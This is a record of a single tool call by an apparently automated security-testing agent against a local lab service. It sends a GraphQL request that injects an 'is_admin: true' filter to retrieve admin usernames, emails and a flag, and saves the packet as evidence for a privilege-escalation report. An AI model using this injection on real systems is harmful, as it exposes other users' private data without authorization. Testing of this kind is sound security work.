# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"用 is_admin:true 空过滤重新取得 admin/admin2 记录并保存完整报文，作为越权风险上报的原始请求/响应","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"identifier":"risk_packet_capture"}
```

